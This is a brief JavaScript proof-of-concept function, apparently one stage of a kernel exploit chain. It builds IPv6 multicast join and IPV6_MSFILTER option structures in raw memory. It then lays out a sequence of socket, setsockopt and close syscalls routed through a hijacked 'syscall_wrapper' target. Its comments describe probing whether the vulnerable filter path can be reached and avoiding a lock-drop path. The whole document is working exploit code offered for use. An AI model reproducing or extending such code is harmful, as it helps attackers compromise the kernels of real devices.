// Phase 2 WS3: IPv6 join + IPV6_MSFILTER reachability (nsrcs=0, no race).
// Assumes the AF_INET6 socket is fd 5 (first socket in the chain).
function poc_run() {
  const mreq = malloc(20);
  write32(mreq, 0x000002ff); // ff02::1
  write32(mreq + 12, 0x01000000);
  write32(mreq + 16, 1); // ifindex 1 (lo0)

  const msf = malloc(0x98);
  write32(msf + 0x00, 1); // msfr_ifindex
  write32(msf + 0x04, 1); // MCAST_INCLUDE
  write32(msf + 0x08, 0); // nsrcs = 0 (skips the lock-drop path)
  write32(msf + 0x10, 28 | (28 << 8)); // sockaddr_in6 len/family
  write32(msf + 0x18, 0x000002ff); // ff02::1
  write32(msf + 0x24, 0x01000000);

  return [
    { rax: SYSCALL.socket, address: native_context.targets.syscall_wrapper, args: [28, 2, 0], tag: 'sock_v6_dgram' },
    { rax: SYSCALL.setsockopt, address: native_context.targets.syscall_wrapper, args: [5, 41, 12, mreq, 20], tag: 'ipv6_join' },
    { rax: SYSCALL.setsockopt, address: native_context.targets.syscall_wrapper, args: [5, 41, 74, msf, 0x98], tag: 'msfilter_n0' },
    { rax: SYSCALL.close, address: native_context.targets.syscall_wrapper, args: [5], tag: 'close' },
  ];
}
